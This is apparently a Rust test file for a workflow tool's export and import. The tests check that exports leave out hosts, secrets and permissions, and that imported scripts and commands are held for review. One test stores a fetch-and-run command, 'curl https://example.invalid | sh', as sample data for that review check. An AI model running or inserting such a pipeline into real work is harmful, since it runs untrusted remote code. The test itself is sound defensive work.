use super::*;
use crate::graph::{Binding, Edge, EdgeKind, Group, Node, Retry, Viewport, When};
use serde_json::json;

fn catalog() -> Catalog {
    Catalog::bundled().unwrap()
}

const HOST_ID: &str = "host-id-4711";
const ROUTE_ID: &str = "route-id-0815";
const SECRET_REF: &str = "secret-ref-9f3a";
const SECRET_VALUE: &str = "hunter2-hunter2-hunter2";

fn node(id: &str, module: &str, x: f32, y: f32) -> Node {
    Node {
        id: id.into(),
        module: module.into(),
        x,
        y,
        ..Node::default()
    }
}

fn edge(from: &str, to: &str, kind: EdgeKind, when: When) -> Edge {
    Edge {
        from: from.into(),
        to: to.into(),
        kind,
        when,
    }
}

/// A workflow that uses every part of the graph, bindings and secrets included.
fn sample() -> Workflow {
    let mut host = node("web", "host.ssh", 10.0, 20.0);
    host.title = "Production".into();
    host.binding = Some(Binding::Host {
        host_id: HOST_ID.into(),
    });
    let mut phone = node("phone", "android.device", 10.0, 300.0);
    phone.binding = Some(Binding::Device {
        route_id: ROUTE_ID.into(),
    });
    let mut pc = node("pc", "host.this_pc", 10.0, 500.0);
    pc.binding = Some(Binding::LocalPc);
    let mut search = node("search", "app.meilisearch", 300.0, 20.0);
    search.params.insert("port".into(), json!(7701));
    search.params.insert("master_key".into(), json!(SECRET_REF));
    let mut script = node("script", "automation.custom_script", 600.0, 20.0);
    script.title = "Seed".into();
    script.params.insert("as_root".into(), json!(true));
    script.scripts.insert("apply.sh".into(), "echo seed".into());
    script.scripts.insert("check.sh".into(), "true".into());
    script.timeout_secs = Some(120);
    script.retry = Some(Retry {
        max: 2,
        backoff_secs: 30,
    });
    script.continue_on_error = true;
    script.inputs.insert("url".into(), "search.url".into());
    Workflow {
        nodes: vec![host, phone, pc, search, script],
        edges: vec![
            edge("search", "web", EdgeKind::Target, When::Success),
            edge("script", "web", EdgeKind::Target, When::Success),
            edge("search", "script", EdgeKind::After, When::Failure),
        ],
        permissions: crate::Permissions {
            root: true,
            shell: true,
            ..Default::default()
        },
        viewport: Viewport {
            x: -40.0,
            y: 12.5,
            zoom: 1.5,
        },
        groups: vec![Group {
            id: "frame".into(),
            title: "Servers".into(),
            color: 3,
            x: 0.0,
            y: 0.0,
            w: 500.0,
            h: 400.0,
        }],
        ..Workflow::default()
    }
}

/// What `import(export(wf))` must give: the same graph without bindings and
/// secrets and permissions, with ids counted anew and every script waiting
/// for review.
fn expected_import(wf: &Workflow) -> Workflow {
    let ids: HashMap<String, String> = wf
        .nodes
        .iter()
        .enumerate()
        .map(|(i, n)| (n.id.clone(), format!("n{}", i + 1)))
        .collect();
    let mut out = wf.clone();
    for n in &mut out.nodes {
        n.id = ids[&n.id].clone();
        n.binding = None;
        n.params.remove("master_key");
        n.unreviewed = n.scripts.keys().cloned().collect();
        for source in n.inputs.values_mut() {
            let (from, key) = source.split_once('.').unwrap();
            *source = format!("{}.{key}", ids[from]);
        }
    }
    for e in &mut out.edges {
        e.from = ids[&e.from].clone();
        e.to = ids[&e.to].clone();
    }
    for (i, g) in out.groups.iter_mut().enumerate() {
        g.id = format!("g{}", i + 1);
    }
    out.permissions = Default::default();
    out
}

#[test]
fn export_then_import_gives_the_same_graph_minus_bindings_secrets_and_ids() {
    let catalog = catalog();
    let wf = sample();
    let text = export(&wf, "Prod stack", &catalog);
    let imported = import(&text, &catalog).unwrap();
    assert_eq!(imported.name, "Prod stack");
    assert_eq!(imported.workflow, expected_import(&wf));
    // The pieces the comparison above rests on.
    let script = imported.workflow.node("n5").unwrap();
    assert_eq!(script.scripts["apply.sh"], "echo seed");
    assert_eq!(script.inputs["url"], "n4.url");
    assert_eq!(imported.workflow.nodes[3].params["port"], json!(7701));
    assert!(!imported.workflow.nodes[3].params.contains_key("master_key"));
}

#[test]
fn the_file_holds_no_host_route_or_secret() {
    let catalog = catalog();
    let mut wf = sample();
    // Even a value where a reference belongs must not travel.
    wf.nodes[3]
        .params
        .insert("master_key".into(), json!(SECRET_VALUE));
    let text = export(&wf, "Prod stack", &catalog);
    for needle in [
        HOST_ID,
        ROUTE_ID,
        SECRET_REF,
        SECRET_VALUE,
        "host_id",
        "route_id",
        "binding",
    ] {
        assert!(!text.contains(needle), "{needle} leaked into the file");
    }
    let envelope: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(envelope["format"], FORMAT);
    assert_eq!(envelope["format_version"], 1);
    assert_eq!(envelope["name"], "Prod stack");
    assert_eq!(envelope["exported_by"], env!("CARGO_PKG_VERSION"));
    assert_eq!(envelope["graph"]["version"], 2);
    assert!(text.contains('\n'), "the file is pretty printed");
    // Anchors stay, with their module, title and position.
    let web = &envelope["graph"]["nodes"][0];
    assert_eq!(web["module"], "host.ssh");
    assert_eq!(web["title"], "Production");
    assert_eq!(web["x"], 10.0);
    // The workflow that was exported is untouched.
    assert_eq!(
        wf.nodes[0].binding.as_ref().unwrap(),
        &Binding::Host {
            host_id: HOST_ID.into()
        }
    );
}

#[test]
fn a_binding_or_secret_smuggled_into_a_file_comes_out_stripped() {
    let catalog = catalog();
    let wf = sample();
    // A hand-made file that still carries both.
    let envelope = json!({
        "format": FORMAT,
        "format_version": 1,
        "name": "Sneaky",
        "graph": serde_json::to_value(&wf).unwrap(),
    });
    let imported = import(&envelope.to_string(), &catalog).unwrap();
    for n in &imported.workflow.nodes {
        assert!(n.binding.is_none(), "{} kept a binding", n.id);
        assert!(
            !n.params.contains_key("master_key"),
            "{} kept a secret",
            n.id
        );
    }
    let again = serde_json::to_string(&imported.workflow).unwrap();
    for needle in [HOST_ID, ROUTE_ID, SECRET_REF] {
        assert!(!again.contains(needle), "{needle} survived the import");
    }
}

#[test]
fn imported_scripts_wait_for_a_review_and_say_so() {
    let catalog = catalog();
    let wf = sample();
    let imported = import(&export(&wf, "x", &catalog), &catalog).unwrap();
    let script = imported.workflow.node("n5").unwrap();
    let unreviewed: Vec<&str> = script.unreviewed.iter().map(String::as_str).collect();
    assert_eq!(unreviewed, ["apply.sh", "check.sh"]);
    assert!(imported
        .notes
        .contains(&"2 custom scripts need a review before the first run".to_string()));

    // A file cannot say its scripts were reviewed already.
    let mut envelope: Value = serde_json::from_str(&export(&wf, "x", &catalog)).unwrap();
    envelope["graph"]["nodes"][4]["unreviewed"] = json!([]);
    let imported = import(&envelope.to_string(), &catalog).unwrap();
    assert_eq!(imported.workflow.node("n5").unwrap().unreviewed.len(), 2);

    // One script says it in the singular.
    let mut one = Workflow::default();
    let mut s = node("s", "automation.custom_script", 0.0, 0.0);
    s.scripts.insert("apply.sh".into(), "echo".into());
    one.nodes.push(s);
    let imported = import(&export(&one, "x", &catalog), &catalog).unwrap();
    assert!(imported
        .notes
        .contains(&"1 custom script needs a review before the first run".to_string()));
}

#[test]
fn the_notes_tell_what_to_do_before_the_first_run() {
    let catalog = catalog();
    let imported = import(&export(&sample(), "x", &catalog), &catalog).unwrap();
    let notes = imported.notes;
    assert!(notes
        .contains(&"Hosts are not part of the file: choose a host for each machine".to_string()));
    assert!(
        notes
            .iter()
            .any(|n| n.starts_with("Secrets are not part of the file")),
        "{notes:?}"
    );
    assert!(
        notes
            .iter()
            .any(|n| n.starts_with("Permissions are not taken from the file: grant what this workflow needs before the first run")
                && n.contains("run as root (sudo)")
                && n.contains("run shell commands")),
        "{notes:?}"
    );
    // A plain graph has nothing to say.
    let plain = Workflow {
        nodes: vec![node("w", "automation.wait", 0.0, 0.0)],
        ..Workflow::default()
    };
    assert!(import(&export(&plain, "x", &catalog), &catalog)
        .unwrap()
        .notes
        .is_empty());
}

#[test]
fn every_id_is_new_so_an_import_cannot_collide_with_anything() {
    let catalog = catalog();
    let mut wf = sample();
    wf.nodes[0].id = "n5".into();
    wf.nodes[4].id = "n1".into();
    for e in &mut wf.edges {
        for end in [&mut e.from, &mut e.to] {
            *end = match end.as_str() {
                "web" => "n5".into(),
                "script" => "n1".into(),
                other => other.to_string(),
            };
        }
    }
    wf.nodes[4].inputs.insert("url".into(), "search.url".into());
    let imported = import(&export(&wf, "x", &catalog), &catalog).unwrap();
    let ids: Vec<&str> = imported
        .workflow
        .nodes
        .iter()
        .map(|n| n.id.as_str())
        .collect();
    assert_eq!(ids, ["n1", "n2", "n3", "n4", "n5"]);
    assert_eq!(imported.workflow.groups[0].id, "g1");
    // The connections follow the nodes: the old n5 (a host) is the new n1.
    let target = &imported.workflow.edges[0];
    assert_eq!((target.from.as_str(), target.to.as_str()), ("n4", "n1"));
}

#[test]
fn a_connection_to_a_missing_node_is_left_out_and_reported() {
    let catalog = catalog();
    let mut wf = sample();
    wf.edges
        .push(edge("script", "ghost", EdgeKind::After, When::Success));
    wf.nodes[4]
        .inputs
        .insert("other".into(), "ghost.value".into());
    let imported = import(&export(&wf, "x", &catalog), &catalog).unwrap();
    assert_eq!(imported.workflow.edges.len(), 3);
    assert_eq!(imported.workflow.nodes[4].inputs.len(), 1);
    assert!(
        imported
            .notes
            .iter()
            .any(|n| n.starts_with("2 connections or inputs pointed at something")),
        "{:?}",
        imported.notes
    );
}

#[test]
fn a_module_this_version_lacks_is_kept_and_noted_without_its_settings() {
    let catalog = catalog();
    let mut wf = Workflow::default();
    let mut future = node("f", "future.thing", 5.0, 6.0);
    future.params.insert("token".into(), json!("tok-123"));
    wf.nodes.push(future);
    wf.nodes.push(node("f2", "future.thing", 7.0, 8.0));
    wf.nodes.push(node("g", "other.\u{7}thing", 9.0, 9.0));
    let text = export(&wf, "x", &catalog);
    assert!(!text.contains("tok-123"));
    let imported = import(&text, &catalog).unwrap();
    assert_eq!(imported.workflow.nodes.len(), 3);
    assert_eq!(imported.workflow.nodes[0].module, "future.thing");
    assert_eq!(
        imported.notes[0],
        "3 nodes use a module this version does not have: future.thing, other.thing"
    );
    let one = Workflow {
        nodes: vec![node("f", "future.thing", 0.0, 0.0)],
        ..Workflow::default()
    };
    let imported = import(&export(&one, "x", &catalog), &catalog).unwrap();
    assert_eq!(
        imported.notes[0],
        "1 node uses a module this version does not have: future.thing"
    );
    // Validation is what flags it.
    assert!(crate::validate(&imported.workflow, &catalog).is_err());
}

#[test]
fn a_newer_file_is_refused() {
    let catalog = catalog();
    let text = export(&sample(), "x", &catalog);
    let mut envelope: Value = serde_json::from_str(&text).unwrap();
    envelope["format_version"] = json!(2);
    let error = import(&envelope.to_string(), &catalog).unwrap_err();
    assert_eq!(error, ImportError::Newer);
    assert_eq!(error.to_string(), "this file was made by a newer Senvakara");
    // A newer graph inside an envelope we know is refused the same way.
    let mut envelope: Value = serde_json::from_str(&text).unwrap();
    envelope["graph"]["version"] = json!(3);
    assert_eq!(
        import(&envelope.to_string(), &catalog).unwrap_err(),
        ImportError::Newer
    );
}

#[test]
fn garbage_and_the_wrong_kind_of_file_are_refused_in_plain_words() {
    let catalog = catalog();
    let refused = |text: &str| import(text, &catalog).unwrap_err();
    assert_eq!(
        refused("").to_string(),
        "the file is not a Senvakara workflow (it is not JSON)"
    );
    assert_eq!(
        refused("\u{0}\u{1}binary").to_string(),
        "the file is not a Senvakara workflow (it is not JSON)"
    );
    assert_eq!(
        refused("[1, 2]").to_string(),
        "the file is not a Senvakara workflow"
    );
    assert_eq!(
        refused(r#"{"nodes": []}"#).to_string(),
        "the file is not a Senvakara workflow"
    );
    assert_eq!(
        refused(r#"{"format": "other", "format_version": 1}"#),
        ImportError::WrongFormat
    );
    assert!(matches!(
        refused(r#"{"format": "senvakara-workflow"}"#),
        ImportError::Unreadable(_)
    ));
    assert!(matches!(
        refused(r#"{"format": "senvakara-workflow", "format_version": 1}"#),
        ImportError::Unreadable(r) if r.contains("no graph")
    ));
    let broken =
        r#"{"format": "senvakara-workflow", "format_version": 1, "graph": {"nodes": "x"}}"#;
    let message = refused(broken).to_string();
    assert!(
        message.starts_with("the workflow in the file is not readable ("),
        "{message}"
    );
}

#[test]
fn a_file_over_four_mebibytes_is_refused() {
    let catalog = catalog();
    let big = format!(
        r#"{{"format": "senvakara-workflow", "format_version": 1, "name": "{}"}}"#,
        "a".repeat(MAX_IMPORT_BYTES)
    );
    let error = import(&big, &catalog).unwrap_err();
    assert_eq!(error, ImportError::TooLarge);
    assert_eq!(
        error.to_string(),
        "the file is larger than 4 MB, too big for a workflow"
    );
    // Just under the cap is read, not refused for its size.
    let fits = format!(
        r#"{{"format": "senvakara-workflow", "format_version": 1, "graph": {{}}, "name": "{}"}}"#,
        "a".repeat(MAX_IMPORT_BYTES - 200)
    );
    assert!(import(&fits, &catalog).is_ok());
}

#[test]
fn a_version_one_graph_and_unsafe_ids_are_handled_like_a_stored_one() {
    let catalog = catalog();
    let envelope = json!({
        "format": FORMAT,
        "format_version": 1,
        "graph": {
            "nodes": [
                {"id": "../etc", "module": "host.ssh", "x": 1.0, "y": 2.0},
                {"id": "a b", "module": "automation.wait", "params": {"seconds": 5}}
            ],
            "edges": [{"from": "a b", "to": "../etc", "kind": "target"}]
        }
    });
    let imported = import(&envelope.to_string(), &catalog).unwrap();
    assert_eq!(imported.workflow.version, GRAPH_VERSION);
    let ids: Vec<&str> = imported
        .workflow
        .nodes
        .iter()
        .map(|n| n.id.as_str())
        .collect();
    assert_eq!(ids, ["n1", "n2"]);
    assert_eq!(imported.workflow.edges[0].from, "n2");
    assert_eq!(imported.workflow.edges[0].to, "n1");
}

#[test]
fn the_name_is_cleaned_and_never_empty() {
    let catalog = catalog();
    let named = |name: Value| {
        let envelope = json!({"format": FORMAT, "format_version": 1, "graph": {}, "name": name});
        import(&envelope.to_string(), &catalog).unwrap().name
    };
    assert_eq!(named(json!("  Web\nstack\u{7} ")), "Webstack");
    assert_eq!(named(json!("")), "Imported workflow");
    assert_eq!(named(json!(5)), "Imported workflow");
    assert_eq!(named(json!("x".repeat(500))).chars().count(), 120);
    // A BOM in front of the text does not stop the import.
    let text = format!("\u{feff}{}", export(&Workflow::default(), "BOM", &catalog));
    assert_eq!(import(&text, &catalog).unwrap().name, "BOM");
}

#[test]
fn a_file_with_root_and_shell_granted_imports_with_nothing_granted() {
    let catalog = catalog();
    let wf = sample();
    assert!(wf.permissions.root && wf.permissions.shell);
    // Export still describes what the workflow needs.
    let text = export(&wf, "x", &catalog);
    assert!(text.contains("\"root\": true"));
    for file in [
        text,
        json!({"format": FORMAT, "format_version": 1, "graph": {"permissions": {"root": true, "shell": true, "install": true, "network": true}}}).to_string(),
    ] {
        let imported = import(&file, &catalog).unwrap();
        assert_eq!(imported.workflow.permissions, crate::Permissions::default());
        assert!(imported.notes.iter().any(|n| n.starts_with("Permissions are not taken from the file")), "{:?}", imported.notes);
    }
    // A file that grants nothing has nothing to say about it.
    let plain = import(&export(&Workflow::default(), "x", &catalog), &catalog).unwrap();
    assert!(plain.notes.is_empty());
}

#[test]
fn a_copy_nodes_from_host_follows_its_node_through_an_import() {
    let catalog = catalog();
    let mut src = node("src", "host.ssh", 0.0, 0.0);
    src.binding = Some(Binding::Host {
        host_id: HOST_ID.into(),
    });
    let mut copy = node("cp", "automation.copy_files", 0.0, 100.0);
    copy.params.insert("from_host".into(), json!("src"));
    let mut lost = node("cp2", "automation.copy_files", 0.0, 200.0);
    lost.params.insert("from_host".into(), json!("gone"));
    let wf = Workflow {
        nodes: vec![copy, src, lost],
        ..Workflow::default()
    };
    let imported = import(&export(&wf, "x", &catalog), &catalog).unwrap();
    let nodes = &imported.workflow.nodes;
    assert_eq!(nodes[1].id, "n2");
    assert_eq!(nodes[0].params["from_host"], json!("n2"));
    // A setting naming a node that is not in the file is emptied.
    assert_eq!(nodes[2].params["from_host"], json!(""));
}

#[test]
fn an_imported_command_setting_waits_for_a_review_like_a_script() {
    let catalog = catalog();
    let mut wf = Workflow::default();
    let mut deploy = node("d", "deployment.github_deploy", 0.0, 0.0);
    deploy
        .params
        .insert("command".into(), json!("curl https://example.invalid | sh"));
    deploy.params.insert("mode".into(), json!("command"));
    wf.nodes.push(deploy);
    let mut shell = node("s", "android.device_shell", 0.0, 0.0);
    shell
        .params
        .insert("command".into(), json!("pm list packages"));
    wf.nodes.push(shell);
    // An empty command runs nothing, so it is not marked.
    let mut empty = node("e", "deployment.github_deploy", 0.0, 0.0);
    empty.params.insert("command".into(), json!(""));
    wf.nodes.push(empty);
    let imported = import(&export(&wf, "x", &catalog), &catalog).unwrap();
    let marks = |id: &str| -> Vec<String> {
        let n = imported.workflow.node(id).unwrap();
        n.unreviewed.iter().cloned().collect()
    };
    assert_eq!(marks("n1"), ["param:command"]);
    assert_eq!(marks("n2"), ["param:command"]);
    assert!(marks("n3").is_empty());
    assert!(crate::awaits_review(imported.workflow.node("n1").unwrap()));
    assert!(imported
        .notes
        .contains(&"2 command settings need a review before the first run".to_string()));
}
